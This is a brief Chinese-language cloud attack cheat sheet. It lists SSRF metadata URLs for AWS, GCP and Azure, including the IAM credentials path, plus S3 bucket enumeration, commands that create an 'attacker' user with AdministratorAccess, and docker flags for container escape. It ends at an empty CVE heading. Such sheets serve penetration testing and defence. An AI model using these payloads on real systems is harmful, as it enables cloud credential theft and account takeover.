# 云安全漏洞

## 1. SSRF元数据攻击

### AWS

```text
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/user-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

### GCP

```text
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/hostname
```

### Azure

```text
http://169.254.169.254/metadata/instance?api-version=2021-02-01
```

## 2. S3存储桶错配

### 公开访问

```text
https://s3.amazonaws.com/bucket-name
https://bucket-name.s3.amazonaws.com
```

### 枚举

```text
aws s3 ls s3://bucket-name/
```

## 3. IAM权限提升

### 创建管理员用户

```text
aws iam create-user --user-name attacker
aws iam attach-user-policy --policy-arn arn:aws:iam::aws:policy/AdministratorAccess --user-name attacker
```

## 4. K8s容器逃逸

### 特权容器

```bash
docker run --privileged
```

### 挂载宿主机

```bash
docker run -v /:/host
```

### 利用CVE
